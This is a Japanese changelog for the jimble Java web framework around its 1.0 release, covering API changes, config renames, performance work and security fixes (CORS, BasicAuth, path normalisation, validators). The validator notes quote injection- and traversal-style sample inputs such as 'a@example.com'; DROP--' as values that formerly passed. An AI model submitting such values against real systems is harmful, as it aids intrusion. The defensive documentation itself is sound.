| **`RequestSource.headerValues()` / `cookieValues()`**（多値のまま取れる） | `headers()` は<b>同じ名前が2行で来たら `", "` で繋ぎ</b>、`cookies()` は<b>先頭1本だけ採って残りを捨て</b>ます。1.0 で戻り値の型を変えられないので、<b>捨てる前を見る口を足しました</b>。<br><br>あわせて、**同じ名前の Cookie が2本以上来たら警告を出す**ようにしました（値は出しません）。別のパスやドメインに同じ名前で置かれると起こり、<b>どちらが先頭になるかは Cookie の仕様では決まっていません</b>——セッション ID でこれが起きると<b>ログインが不定期に外れます</b>。例外は出ませんし、次のリクエストでは直っていることがあります |
| **`SessionStore.cleanupExpired()`**（`default`。既定は 0） | これまで掃除は `SessionStores.db().cleanupExpired()` と<b>具体クラスを名指しして</b>呼ぶしかありませんでした。設定を Redis に変えた日も<b>そのまま動きます</b>——DB のセッション表だけを掃除しつづけるだけで、例外も警告も出ません。<br><br>`SessionStores.defaultStore().cleanupExpired()` と書けば、<b>保存先が何であっても正しい</b>ようになりました |
| **`SessionStores.replace(SessionStore)`** | 自前の保存先を<b>アプリ全体の既定</b>にできます（`RateLimits.replace` と同じ形）。これまでは `context.sessionStore(...)` で<b>ルートごとに指定して回るしかなく</b>、1本でも書き忘れるとそのルートだけ別の場所を読んでいました |
| **`DB.selectOrThrow` / `selectListOrThrow` / `insertKey`** と `SqlExecuteException` | `select` の `null` には<b>「1件も無かった」と「読めなかった」の2つの意味</b>があり、見分けるには `isError()` を見るしかありません。`if (user == null) return 誰でもない;` と書いたアプリは、<b>DB が読めなかった日に「そんな利用者はいません」と答えます</b>。<br><br>`insert` も同じで、<b>`1` が「id=1」なのか「1件」なのかは表の定義で決まります</b>——採番列を1本足しただけで、呼ぶ側を触っていないのに意味が変わります。<br><br>`...OrThrow` は<b>読めなければ `SqlExecuteException` で止まり</b>、`insertKey` は<b>採番値以外を返しません</b>。**既定の作法（戻り値で返す）は変えていない**ので、`isError()` を見ている既存のコードはそのままです |

### 変わったこと（挙動）

| | |
|---|---|
| **同じテーブル・同じ列が `equals` で等しくなりました**（D-175） | これまでは<b>インスタンスが同じかどうか</b>でした。生成物の `instance()` は**呼ぶたびに新しいものを返す**（D-174。そうしないとクラス初期化の輪で `null` を掴みます）ので、**`Staff.id.table()` と `Staff.instance()` が等しくありません**でした。<br><br>テーブルは**スキーマ名＋テーブル名**、列は**テーブル＋列名**で等しくなります。**型も null 許容も PK も見ません**——それらは同じ列の性質であって、どの列かを決めるものではないからです（見ると*定義を1つ直しただけで別の列*になります）。<br><br>**仮テーブル・仮列（`TemporaryTable` / `TemporaryColumn`）とは等しくなりません。** あちらのスキーマは `empty` です——`where(Data)` は文字列から仮列を作るので、等しくすると**「定義に無い列」が定義済みとして通り**ます。<br><br>**`Column` を `Map` の鍵にしているところは結果が変わります。** `ValidationRules` は `Map<Column, ValidationRule>` で規則を持つので、これまで**同じ列に2つ規則が入り、エラーが2件出て**いた場合に1つになります。`toString` は変えていません（生成物の `SchemaSQL` が文字列連結で使っています） |

### 直していないこと

| | |
|---|---|
| **`IColumn` に型引数はまだありません**（D-175。2.0 で） | `Data.getObject(column)` は戻り値の型が縛られないままです。**型で守れるものがほとんど無い**と分かったためで、`eq` / `gt` が `Object` を受けるのは**設計**です（`1` と `1L` と `"1"` を同じに扱うことをテストが固定しています）。`Column<T>.eq(T)` にするとそれを壊します。守れるのは `getObject` の1つだけで、そのために**jimble 内 750 箇所とアプリ全部の codegen やり直し**は釣り合いません。なお `getObject` は失敗しても**代入したその行で `ClassCastException`** になるので、静かには壊れません |

---

## 1.0.1（2026-09-13）

**1.0.0 で入れてしまった回帰を戻した版。**

> [!WARN]
> **1.0.0 で `codegen` を流したなら、1.0.1 で流し直してください。**
> 1.0.0 が作るテーブルクラスは**共有の静的フィールド（`INSTANCE`）を持つ形**で、
> **クラス初期化が輪になったときにスキーマの定数が `null` になります**。
> ライブラリを上げるだけでは直りません——**生成物のほうを作り直す必要があります。**
>
> ```
> ./gradlew codegen
> ```
>
> 生成物を作り直していない（0.6 以前の生成物のままの）アプリは、この不具合の影響を受けません。

### 直した

| | |
|---|---|
| **生成物のスキーマ定数が `null` になることがありました**（D-174） | **`SELECT` の中身と `FROM` だけが消えた SQL** が発行されます——`SELECT` / `WHERE (...)` / `ORDER BY ...` という形です。<br><br>生成物は**2つのクラスが互いを呼びます**。スキーマクラスはテーブルの定数を持ち（`Oreteki.group = Group.instance()`）、テーブルクラスは自分を作るのにスキーマを `new` します（`new Group(new Oreteki(), "group")`）。1.0.0 では `instance()` が**共有の静的フィールド**を返していたので、**テーブルクラスを先に触るとこの輪が回り**、`Oreteki.group` が**初期化途中の `null`** を掴みました。<br><br>**どちらのクラスを先に触るかで結果が変わります**——スキーマクラスから書き始めたアプリでは再現しません。`instance()` が**毎回 `new` を返す形**（0.6 までと同じ）に戻しました |
| **`from(null)` が黙って通らなくなりました**（D-174） | 通っていたころは、**組み立てでは例外も出ません**でした。気づくのは DB の構文エラーで、そこからは*どこで `null` になったのか*が分かりません。**列も FROM も無いまま `sql()` を呼んだ場合**も落ちます（列を名指ししてあれば、FROM が無くても通ります——`SELECT NOW()` のような文があるので） |

### 変わったこと（挙動）

| | |
|---|---|
| **`Staff.id.table()` は `Staff.instance()` と等しくありません**（D-174） | 1.0.0 で揃えたつもりでしたが、上記のため戻しました。**`Table` / `Column` に `equals` を入れれば直せます**——`equals` の追加はソースもバイナリも互換なので、**1.0 の約束の中で、あとから直せます** |

---

## 1.0.0（2026-09-13）

> [!WARN]
> **この版で `codegen` を流したなら、1.0.1 で流し直してください。**
> 生成物のスキーマ定数が `null` になることがあります（D-174。詳しくは 1.0.1 の節）。

**互換の約束が始まる版。**
ここから先は、[版と互換性](https://jimble.io/ja/versioning)のとおり
**公開 API を壊す前に非推奨期間を1マイナー以上置きます**。

だから 1.0 の前に、**あとから直せない形**を全部片付けました
（`docs/design-1.0.md`。公開 103 パッケージ・署名 4,514 行・設定キー 126 本を通読しています）。

| 直せなくなるもの | どうしたか |
|---|---|
| **公開 record にコンポーネントを足す** | 公開 record を全部 `final class` にしました（7つ） |
| **public フィールドをアクセサにする** | 公開型の public フィールドを全部アクセサにしました（11 型・約 90 本） |
| **`interface` に abstract を足す** | 拡張点に `default` を入れました（`IValidator`）／閉じました（`Dialect`） |
| **`final` を付ける** | 差し替えられない公開クラスに付けました（5つ） |
| **戻り値の型を変える** | `Response.send()` を `Object` → `Response`、`isBatchSuccess` を `List<? extends Number>` に |
| **メソッドを改名する** | `Response.isEmpty()` → `hasBody()`、`allNotStart()` → `stopAll()` |
| **既定値を安全側へ寄せる** | `Cors.allowCredentials` を `false` に |

**同じ形が二度と入らないように、`ApiSurfaceTest` に見張りを2本入れました**——
公開パッケージに public な可変フィールドがあれば落ちる、
`public static final` が `new ArrayList` などなら落ちる。

> [!WARN]
> **設定ファイルは書き直しが要ります。**
> 時間と大きさは**単位を値に書く**形になり（`30m` / `10MiB`）、
> **素の数値は起動時に落ちます**。落ちるときはキー名と直し方が出ます——
> 黙って既定値に倒れることはありません。
> 全部の一覧は [設定](https://jimble.io/ja/config) にあります。

### 上げる前に見るところ

| | |
|---|---|
| **public フィールドがアクセサになりました**（D-173） | `DBConf`（20本）/ `DBSource` / `BatchArgs` / `UserAgentInfo`（14本）/ `Configration`（13本）/ `UploadFile` / `ValidationError` / `SelectListResponse` / `MigrationInfo` / `ResultSetFetcher` / `PropertyUtil.ConstructorInfo`。**`conf.url` は `conf.url()`、`args.forceExecute = true` は `args.forceExecute(true)`** のように読み替えてください。**フィールドはアクセサに置き換えられません**——1.0 のあとは、検証も、遅延計算も、防御的コピーも入れられなくなります |
| **公開 record が `final class` になりました**（D-173） | `SqlSyntax` / `SystemInfo` / `KeyMatch`。**読み方（`value()` など）は変わりません**が、`new` できるのは枠組みの中だけになりました。record はコンポーネントを1つも足せないので、いま外しておかないと 2.0 まで項目が固定されます。`SqlSyntax` は<b>7個が全部 boolean の位置引数</b>で、実際に **Javadoc の並びが実物とズレたまま**でした（`dashCommentNeedsSpace` と `backtickQuote`） |
| **`Response.isEmpty()` が `hasBody()` になりました**（D-173、意味は逆です） | `Response` は `Data`（→ `LinkedHashMap`）を継いでいるので、`isEmpty()` は **`Map#isEmpty()` を意図せず上書き**していました。`Data.summary()` がそこで早期 return するため、**`put(...)` で積んだ Response をログに出すと中身が丸ごと消えていました** |
| **`Response.send()` が `Response` を返します**（D-173） | これまでは `Object` の `null` でした。引数ありの `send(...)` 13 個はすべて `Response` を返すので、**引数無しのときだけ連鎖が切れて**いました。戻り値の型はバイナリ非互換なので、1.0 のあとは 2.0 まで直せません |
| **`Request` / `Response` / `Cors` / `BatchManagerController` が `final` になりました**（D-173） | どれも枠組みが直接 `new` するので、**継承しても差し替わりません**でした。`AbstractBatch.run` も `final` です（バッチが上書きするのは `execute` です） |
| **`BatchExecutor.allNotStart()` が `stopAll()` になりました**（D-173） | `allReleaseNotStart()` は `releaseAll()` です。**`boolean` を返すので名前が問い合わせに見え**、状態を見るつもりで呼んだ監視エンドポイントや管理画面が**全バッチを止める**形でした。読むのは `isAllNotStart()` のままです。あわせて、**DB が無いときに `true`（＝立てられた）を返していた**のを `false` にしました——何も書いていないのに止まったことにしていました |
| **`Cors` の既定が `Allow-Credentials: false` になりました**（D-173） | 以前は `true` で、**`allAllowOrigin()` と並ぶとどの origin にも Cookie 付きを許して**いました。受け取った origin をそのまま返す作りなので、ブラウザが `*` に掛けている制約も効きません。**この2つは同時に指定できなくなりました**（例外になります）。Cookie 付きが要るなら `addAllowOrigin(...)` で名指ししてください |
| **`where(Data)` に知らない演算子を書くと落ちます**（D-173） | `{"id|gte": 3}`（正しくは `ge`）のように表に無い語を書くと、**その条件が黙って消えて**いました。消えた先が `DELETE` や `UPDATE` だと**条件が1つも残らず、表が丸ごと消えます**。SQL は通るし例外も出ないので、気づくのは消えたあとです |
| **条件が1つも無い `DELETE` / `UPDATE` は組めなくなりました**（D-173） | 本当に全行が対象なら **`allRows()`** と書いてください。値が `null` で条件を足さなかった、変数が空だった——どれも同じ形で全行に効きます |
| **`MqExecutor.put` が積めなかったら `MqException` を投げます**（D-173） | これまでは `-1` を返していましたが、**戻り値を見ている呼び出しは1つもありませんでした**——「注文は入ったが、メールのキューだけ無い」という、このクラスが防ぐと言っている事故そのものです。トランザクションの中で呼んでいれば、そのまま巻き戻ります |
| **`Remember.forgetAll` が消せなかったら落ちます**（D-173） | DB が落ちていても `0` を返していたので、**「1つも無かった」と見分けが付きません**でした。ここで消え損なうと、**パスワードを変えても盗まれた Cookie が生き残ります** |
| **`MigrationInfo` は `ofFile()` / `ofJar()` で作ります**（D-173） | 4本のフィールドを1本ずつ埋める形だったので、**3本だけ埋めた中途半端なものが作れて**いました |
| **`Dson.decodes(json, Foo.class)` の戻り値が `Foo` に縛られます**（D-173） | これまでは `<T>` がどこにも縛られておらず、**`Foo f = Dson.decodes(json, Data.class)` がコンパイルを通って代入で落ちて**いました。型を1つだけ渡すときは、その型に縛られます（複数渡す形は今までどおりです） |
| **`DB.isBatchSuccess` が `List<? extends Number>` を受けます**（D-173） | `List<Integer>` で固定していると、**`List<Long>` を受ける版を永久に足せません**（消去したあとの署名が衝突します） |
| **`IValidator` は `validate` だけ実装すればよくなりました**（D-173） | `errorType()` と `settings()` に既定が入りました。3つとも abstract だと、**枠組みがメソッドを1つ足した瞬間にアプリの実装が全部コンパイルエラー**になります。`custom(IValidator)` を公開している以上、足せない interface のままでは 1.0 を出せません |
| **`Log.FieldProvider` は両方の実装が要ります**（D-173） | `value()` に既定があったので **SAM は `name()` のほう**でした——`Log.addFieldProvider(() -> "user_id")` がそのまま通り、**値が永久に付かない項目**が登録できました。コンパイルも通るし例外も出ません。出ないのは項目です |
| **`BasicAuth` のセッションキーが realm ごとになりました**（D-173） | 全部1本だったので、**`/ops` を通ると `/metrics` も素通り**しました。別の利用者で守っているつもりのところが、1回の認証で開きます |
| **時間と大きさは、単位を値に書きます**（D-159） | `session.timeout = 30m` / `upload.max_file_size = 10MiB` の形です。**素の数値は起動時に落ちます。** 単位を名前に書いていたときは、`assets.max_age = 3600000` が**そのまま通って 41 日のキャッシュ**になりました。逆にミリ秒の欄に秒を書けば 1000 分の1です。**どちらも例外もログも出ません。** `MB` は 1000 の3乗、`MiB` は 1024 の3乗（HOCON の決まり）なので、既定値と比べるときは別のものだと思ってください |
| **単位を名前に書いていたキーは、名前が変わりました**（D-159） | `session.timeout_minutes` → `session.timeout = 30m`、`sse.retry_millis` → `sse.retry = 3s`、`auth.lockout.forget_hours` → `auth.lockout.forget = 24h` のように、**末尾の単位を落としました**（29 本）。`assets.max_age` のように元から無単位だったものは**名前はそのまま、値に単位が要ります**。対応表は [設定キー一覧](https://jimble.io/ja/config#設定キー一覧) に |
| **`db.<名前>` の綴りが snake_case に揃いました**（D-159） | `maximumPoolSize` → `maximum_pool_size`、`idleTimeout` → `idle_timeout`、そして **`scheme` → `schema`**（綴り違いでした）。**古い綴りもまだ読めますが、起動時に1度だけ警告が出ます。** あわせて、**この表に無いキーを書くと起動時に落ちます**——以前は `hasPath` で1つずつ拾っていたので、**綴りを間違えたキーは何も言わずに無視され**、`maximum_pool_size` を打ち間違えたアプリは**プールが既定のまま**でした |
| **`cipher.*` を設定しているなら、`hash.password.encrypt` も書いてください**（D-159） | 書いていないと**起動時に落ちます**。既定は「`cipher.key` と `cipher.iv` の**両方**が揃っていれば true」でしたが、Javadoc も CHANGELOG も要件も**「`cipher.key` があれば true」**と書いていました。つまり **`cipher.key` だけ足したアプリは false のまま**で、**あとから `cipher.iv` を足した瞬間に反転**し、保存済みの BCrypt が「暗号化済み」として読まれて**全員ログインできなくなります**。`cipher.*` をまったく書いていないアプリは、これまでどおり何も書かなくて構いません |
| **`upload.max_total_size` の既定が 10MiB になりました**（D-159） | 以前は 50MiB でしたが、`server.max_request_size`（10MiB）に頭を押さえられて**決して届きませんでした**。しかも出るのはアップロードのエラーではなく別の失敗です。**いまは超えていると起動時に落ちます**——大きいものを受けるなら、**両方**上げてください |
| **CSRF トークンの寿命が `csrf.max_age`（既定1日）になりました**（D-159） | 以前は `cookie.max_age`（既定1年）に相乗りしていたので、**アプリが `cookie.max_age` を短くすると CSRF も一緒に短くなり**、出るのは「CSRF トークンがありません」の 403 だけでした |
| **`per=all` に上限が付きました**（D-159） | `paging.max_per`（既定 200）です。以前は上限が無く、**誰でも `?per=all` と打つだけで全件を引けました**。本当に全件が要るなら `paging.max_per = 0` にしてください。あわせて設定キー名を **`paging.name_page` / `paging.name_per`** に改めました——`paging.per` は**リクエストパラメータの名前**を入れる欄なのに件数に見え、`paging.per = 50` と書くと**パラメータ名が `"50"` になって** `?per=20` が読まれなくなっていました |
| **内部実装が `internal` へ移りました**（D-160） | **`io.jimble.<モジュール>.internal` から下は全部内部**です（`io.jimble.db.sql.query.dsl.select` → `io.jimble.db.internal.sql.query.dsl.select` など、49 パッケージ）。**`import` に `internal` が出てきたら、触ってはいけないもの**だと名前で分かります。1.0 を出したあとでは動かせないので、**利用者がいないうちにやりました**。<br>**逆に、公開へ戻したものが2つあります**——`io.jimble.util.log.encoder`（`logback.xml` に書くクラス名）と `io.jimble.db.cli`（Gradle を使わない CI で打つクラス名）です。**設定ファイルに書かせるもの・コマンドで打たせるものは、`import` されなくても公開 API** なので、`internal` には入れません |
| **`io.jimble.mcp.*` は 1.0 の約束の対象外になりました**（D-158） | [MCP](https://jimble.io/ja/mcp) は2年で5版が出ており、毎回破壊的な変更が入ります。jimble は1版だけ実装するので、仕様が動くたびに**「公開 API を壊す」か「仕様に追随しない」かの二択**になり、**「壊す前に非推奨期間を1マイナー置く」と同居できません**。あわせて **`McpProtocol.VERSION` を `version()` にしました**——`public static final String` は**アプリのバイトコードへ焼き付く**ので、定数のままだと jimble を上げても**古い版の文字列を持ち続け、警告も出ません** |
| **`new Principal(...)` と書いていませんか**（D-157） | `Principal` が record ではなくなりました。**`Principal.of(...)` に書き換えてください**（引数は同じです）。`id()` / `name()` / `role()` / `hasRole()` / `ANONYMOUS` はそのままです。record をやめたのは、**あとからテナントIDや複数役割を足せるようにする**ためです——record はコンポーネントを1つも足せません。ドキュメントの例はもともと `Principal.of(...)` なので、そのとおりに書いていれば影響はありません |
| **`Dialect` を自分で実装していませんか**（D-157） | `Dialect` が `sealed` になり、**実装は MySQL と PostgreSQL の2つだけ**になりました。もっとも、`Dialects.of()` は最初からべた書きの表で製品を選んでおり、**自前の方言を設定から選ぶ道はありませんでした**——**開いている顔をして閉じていた**のを、見たとおりにしただけです。対応してほしい製品があれば、枠組みに足す形で受け付けます |
| **同じ名前の `AttributeKey` を2つ作っていませんか**（D-157） | 同名のキーが2つあると**起動時に落ちます**。動き自体は正しくなった（下記）のですが、**ログで見分けが付かない**ためです。どちらかの名前を変えてください |
| **入力の検証が、これまで通していたものを落とします**（D-161） | 検証器を1つずつ動かして確かめたところ、**4件が壊れていました**。いちばん大きいのは **`bool()` が何も検証していなかった**ことです——`yes` も `はい` も `-1` も通り、しかも**読み出し側は同じ値を `false` と読む**ので、**「はい」と答えた人が「いいえ」として保存されていました**。いまは `true` / `false` / `1` / `0`（大小は問いません）だけを通します。**フォームに `yes` / `no` を送っている画面があれば、送る値を直してください** |
| **`email()` `url()` `domain()` `regex()` `characterType()` が全体一致になりました**（D-161） | 以前は**部分一致**だったので、**中にそれらしい文字列が入っていれば通りました**——`こんにちは a@example.com です` も `a@example.com'; DROP--` も `email()` を、`https://example.com` も `example.com/../etc` も `domain()` を通っていました。**まっとうな値は1つも落ちません**（確認済み）。ただし **`regex("[0-9]{4}")` は「全体が4桁の数字」の意味になりました**——部分一致させたいときは `.*` で挟んでください。あわせて、**Java の `$` は末尾の改行1つの手前にも当たる**ので、半角数字だけを許した `characterType(...)` に **`"12\n"` が通っていました**。これも落ちるようになりました |
| **`number()` が `NaN` / `Infinity` / `1d` / `1f` / `0x10` / `" 1 "` を落とします**（D-161） | `Double.parseDouble` が**Java のソースに書ける綴りを全部受け付ける**ためでした。**`NaN` がいちばん危険です**——`NaN` との比較は `<` も `>` も必ず false なので、**`min` も `max` もすり抜けます**。`number(0, 10)` と書いてあるのに、**範囲の検査ごと無効になっていました**。前後の空白を落とさなくなったのは **`integer()` と揃える**ためです（あちらは元から落としません） |
| **`date()` は暦として正しいかを見ていません**（D-161、直していません） | `2026-13-01`（13月）も `2026-02-31`（2月31日）も `2026-09-12x`（後ろにゴミ）も**通ります**。`date()` は DB の読み出しやリクエスト変換と**同じ共通変換**を通っているので、ここだけ締めると影響が枠組み全体に及びます。**意図して残しました**——暦として正しいことまで見たい項目は、`regex(...)` を重ねるか `custom(...)` を書いてください |
| **`CsvWriter` の設定は、書き始める前に**（D-162） | 1行でも書いたあとに `setRecordSeparator` などを呼ぶと、**これまでは黙って無視されていました**——組み立ては最初の `writeLine` で1回だけだからです。**出来上がった CSV は指定したはずの形になっていない**のに、例外もログも出ませんでした。いまは例外になります。あわせて、**誰も読んでいなかった `setBodyWritten` を消しました**（`isBodyWritten()` は残っていて、いまは枠組みが自分で立てます） |
| **`UrlBuilder` がクエリ付きの URL を壊さなくなりました**（D-162） | `https://example.com/a?b=1` にパラメータを足すと、**これまでは `...?b=1?c=2`** になっていました。**2本目から先が「b の値の一部」として読まれます**——こちら側では何も起きず、相手が「そんなパラメータは無い」と答えるだけです。値が `null` のときに落ちていたのも直しました（空文字として送ります） |
| **`XmlData.getListChild()` が空の一覧を返します**（D-162） | これまでは **`null`** でした。`for (XmlData x : xml.getListChild("item"))` は**要素が0本のときだけ NullPointerException** になります——**試したデータに1本でも入っていれば通る**ので、気づかないまま本番に出ます。**`== null` で見ているところがあれば、`isEmpty()` に書き換えてください**（`null` は返らなくなりました）。返る空の一覧は**木に繋がっていない**ので、そこに `add` すると落ちます——足すときは `addChild(...)` を使ってください |
| **検索の `contains` / `starts_with` / `ends_with` が、記号を文字として探します**（D-163） | 検索欄に打たれた `50%` は、これまで**「50 で始まる何か」まで拾って**いました（`%` がそのまま `LIKE` の記号として効いていたため）。`a_c` は `abc` に当たりました。**SQL の注入ではありません**（値はパラメータで渡しています）が、**先頭に `%` を打たれると索引が効かなくなります**——大きい表ではそれだけで応答が返らなくなります。いまは `%` `_` を逃がし、SQL に `ESCAPE '!'` を付けます。**`%` を自分で書きたいときは `like(...)` を使ってください**——あちらは値をそのまま渡します |
| **`in(long[])` が通るようになりました**（D-163） | これまでは `class [J cannot be cast to class [Ljava.lang.Object;` で必ず落ちていました。**素の配列（`long[]` `int[]` など）は一度も通ったことがありません**。同じ書き方が枠組みの中に **12 か所**あり（`IN` 句・パラメータの展開・**ログ**・CSV・マージ・変換）、全部直しました——**`Log.info("x", new int[]{1})` で例外が出ていた**のもこれです |
| **`IPUtil.inRange` が `/32` に当たるようになりました**（D-164） | これまで **`IPUtil.inRange("1.2.3.4", "1.2.3.4/32")` は `false`** でした。範囲を `network + 1` 〜 `broadcast - 1` で作っていたためで、**1台だけを許す一覧のいちばんふつうの書き方が、全員を外して**いました。`/31`（点対点）も同じく空、`10.0.0.0/8` に `10.0.0.0` も `10.255.255.255` も入りませんでした。**IPv6 側は元から正しかった**ので、同じ書き方で片方だけ答えが違っていました。**許可一覧を `IPUtil` で書いているなら、通る相手が増えます**——意図した範囲かどうか、いちど見直してください |
| **`Validator.validate` は必ず `Data` を返します**（D-164） | これまでは `null` を返す顔をしていましたが、**実際には返しませんでした**（中で呼ぶ `ValidationRules.validate` がエラー0件でも空の `Data` を返すため）。**`!= null` で判定していると、全部のリクエストが弾かれます**——**`isEmpty()` で見てください**。あわせて、**束を複数渡したときに、あとの束が前の束のエラーを丸ごと消していた**のも直しました（エラーはテーブル名の下にまとまるので、階層ごと入れ替わっていました） |
| **公開クラスに残っていた動作確認用の入口を2つ消しました**（D-164） | `IPUtil.main` と `BotUtil.loadTest` です。どちらも API として使うものではありませんでした |
| **`BotUtil2` が `BotUtil` になりました**（D-164） | 初代の `BotUtil` は**定義ファイルを同梱しておらず**、読めなかったときの逃げ道が**移送元のディレクトリ構成のまま**だったので、**一覧が常に0件**で動いていました——true を返すのは「名乗りが空のとき」だけで、**巡回は全部「人」として数えられます**。誰も呼んでいなかったので**消して、2代目に名前を譲りました**。`BotUtil2` を直接呼んでいる箇所があれば、**`BotUtil` に書き換えてください**（引数と戻りは同じです） |
| **helidon の接続まわりを設定から読めるようになりました**（D-165） | `server.backlog`（既定 1024）/ `server.write_queue_length`（既定 0）/ `server.smart_async_writes`（既定 false）です。**既定は helidon と同じ**なので、書かなければ振る舞いは変わりません。<br>**`smart_async_writes` は単独では効きません**——`write_queue_length` が **2 以上**でないと helidon はこの値を読まない（列が無いため）ので、**0 か 1 のまま `true` と書くと起動時に落ちます**。黙って無視すると「効いているのに速くならない」としか見えなくなるためです |
| **ルーティングに2つ設定が増えました**（D-166） | `router.ignore_case`（既定 false）と `router.redirect_to_canonical`（既定 false）です。**どちらも切れているので、書かなければ振る舞いは変わりません**。<br>**末尾のスラッシュと連続したスラッシュは、前から無視しています**（`/a/b` `/a/b/` `/a//b` `//a/b` は同じルート）。`redirect_to_canonical` を入れると、そこから**1つの URL へ 301 で寄せます**——`GET` と `HEAD` だけで、`POST` はそのまま受けます（301 だと**ブラウザが本文を落として `GET` に化ける**ためです）。<br>`ignore_case` は**ルートに書いた固定の部分だけ**を見ません。`/Users/{id}` なら `Users` だけで、**`{id}` の値は1文字も変えません**。**前段のプロキシの ACL や `before` フックがパス文字列で判定していると、`/ADMIN` がそちらだけすり抜けます**——`redirect_to_canonical` を一緒に入れてください |
| **`context.request().path()` のスラッシュが揃いました**（D-166） | `//admin/` は **`/admin`** として返ります。ルーターは前からそう見ていたので、**ルーターとアプリでパスが食い違っていた**のを揃えたものです（`before` フックがパス文字列で判定していると、`//admin` だけがすり抜けていました）。**受け取ったままのパスが要るときは `rawPath()`** を使ってください |
| **1リクエストの割り当てが減りました**（D-167） | アクセスログを切った状態で **5069 → 2583 byte**（時間も 3952 → 1486ns）、既定のままでも **8439 → 6994 byte** です。**設定は変わりません**——中で無駄に作っていたものを作らなくしただけです。<br>内訳は2つ。**(1) メトリクスの名前をリクエストごとに `String.format` で組み立てていました**（1039 byte。**数える処理そのものは 0 byte です**）。**(2) `server.access_log` などをリクエストごとに読み直していました**（`Conf.getBoolean` は1回 143 byte です）。設定は**入れ替わったときだけ**読み直すようにしました |
| **`metrics.enabled` が増えました**（D-167、既定 `true`） | `false` にすると `count` / `record` / `gauge` が何もしなくなり、`Metrics.snapshot()` は空になります。**速くはなりません**——上記のとおり、もう費用がほとんど残っていません。数えた値をどこにも出していないアプリのための設定です |
| **`Route` に `label()` と `metricName()` が増えました**（D-167） | `"GET /posts/{id}"` と `"http.GET /posts/{id}"` を**登録時に1度だけ**作って持ちます。自分でメトリクスやトレースの名前を作っているなら、**組み立て直さずにこちらを使ってください** |
| **ルーティングが軽くなりました**（D-168） | 1回のマッチが **552 → 256 byte**（深さ4）、**深いパスほど効きます**（深さ8で 744 → 288）。どのルートにも当たらないときは **512 → 160 byte** です。**書き方も設定も変わりません**——パスをセグメントごとに `String` へ割るのをやめ、区切りの位置だけ覚えて直に突き合わせるようにしました。`%` を含むパスの扱い（要件 F-R-23）も、末尾・連続スラッシュの扱い（F-R-24）も**そのままです** |
| **アクセスログ1行が軽くなりました**（D-169） | **3362 → 2293 byte**、1リクエスト全体で **5635 → 4667 byte**（時間は 2832 → 1830ns）です。メッセージの組み立てを `String.format` から連結に変え、`method()` / `path()` / `address()` が **`request()` の Data を作らせない**ようにしました |
| **`Log.access` に「項目を詰めてもらう」形が増えました**（D-170） | `Log.access(message, isBot, fields -> { ... })` です。**枠組みの項目（実行 ID・SQL 実行回数など）が入った `Data` が渡ってくる**ので、そこへ足すだけになります。これまでは呼ぶ側と `Log` 側で **Map が2つ**でき、片方をもう片方へ写していました（1095 → 648 byte）。<br>**いまの `Log.access(message, fields, isBot)` はそのまま使えます**——中で新しいほうを呼ぶだけです。あわせてアクセスログ1行が **2293 → 1760 byte**、1リクエスト全体が **4667 → 4143 byte** になりました |
| **Context の生成が軽くなりました**（D-171） | **1176 → 975 byte**、1リクエスト全体で **4143 → 4015 byte** です。実行 ID を作るのに `Long.toUnsignedString` を3回呼んで連結していた（中間の文字列が3つできて 339 byte）のを、36 進の桁を直に書く形にしました。**実行 ID の文字列は1文字も変わりません**——ログを辿る鍵なので、形は動かしていません |
| **負荷測定にログ設定が入りました**（D-172） | `jimble-load` にログ設定が無く、`jimble` の相手だけ **logback の既定**で動いていました（アクセスログのフィールドが落ちて**安く**、helidon の起動ログが流れて**高く**出ます）。雛形と同じ JSON を出す `logback.xml` を置き、**1行を組み立てるが書き出さない** `jimble-lognop` を相手に足しました。2コアの台・1接続で測ると、**jimble-nolog は素の helidon の 94%**（p50 の差 0µs）、**アクセスログ1行は組み立てで 10µs・書き出しで 110µs** です |
| **`request()` の Data を書き換えても、`method()` / `path()` / `address()` の戻りは変わりません**（D-169） | それぞれが自分で値を覚えるようになったためです。**`request()` を書き換える使い方は案内していません**でしたが、もしそうしているところがあれば効かなくなります |

### 変わったこと（挙動）

| | |
|---|---|
| **`Data.getStringOptional` が書き込まなくなりました**（D-173） | 読み取りのはずが、無かったキーを `put(key, "")` していました。**1回読んだだけで、その `Data` の JSON に空のキーが増えます**——リクエストのボディをログに出す、レスポンスをそのまま返す、ハッシュを取って比べる。どれも**「読んだかどうか」で結果が変わって**いました |
| **同じヘッダが2行で来たときの区切りが `", "` になりました**（D-173） | 以前は全部 `";"` でした。HTTP で複数値を1行にまとめる区切りは `", "` で、`";"` は**その中のパラメータの区切り**です（`Accept: text/html;q=0.9` の `;`）。つまり `Accept: a, b` と `Accept: c` が2行で来ると **`a, b;c`** になり、**`c` が `b` のパラメータとして読まれて**いました。`Cookie` だけは中身の区切りに合わせて `"; "` です |
| **`DB.execute` の戻り値が「成功したか」になりました**（D-173） | これまでは JDBC の `Statement#execute()` をそのまま返していました——あれは**「結果セットが返ってきたか」**であって成功ではないので、**`DELETE` も `CREATE TABLE` も、うまくいったのに false** でした。Javadoc も1行もありませんでした |
| **ブロックに書いた属性の `null` も届きます**（D-173） | ルートに直接書いた `null` は値として入るのに、**ブロックに書いた `null` は黙って捨てられて**いました。外側で立てておいて内側で `null` にして外す、という書き方が**外れずに通り**ます |
| **`Cors` の許可一覧が読み取り専用になりました**（D-173） | `allowedOrigins().add(...)` で足せてしまいましたが、**マッチャは `addAllowOrigin` のときにしか作り直さない**ので、**足したぶんは以後ずっと無視され**ていました。「許可したのに CORS で落ちる」の原因です |
| **`UserAgentInfo.DEVICE_LIST` / `OS_LIST` が読み取り専用になりました**（D-173） | `public static final ArrayList` だったので、**アプリから `clear()` できて、消えるのはプロセス全体で1つの一覧**でした |
| **`cookie.secret` をあとから入れられるようになりました**（D-159） | `cookie.accept_unsigned = true` の間は、**署名の無い Cookie も読みます**。以前は `cookie.secret` を初めて設定した瞬間に `sid` / `csrf_token` / `remember` / flash が**全部いっぺんに捨てられ**、**全員ログアウト、フォームは 403** でした——しかも**例外もログも出ません**（署名の合わない Cookie を捨てるのは正しい動きなので）。書くほうは最初から署名するので、放っておけば入れ替わります。**入れ替わったら false に戻してください**（通した回数は `cookie.unsigned` に出ます）。手順は [セッションと Cookie の安全](https://jimble.io/ja/session-security) に |
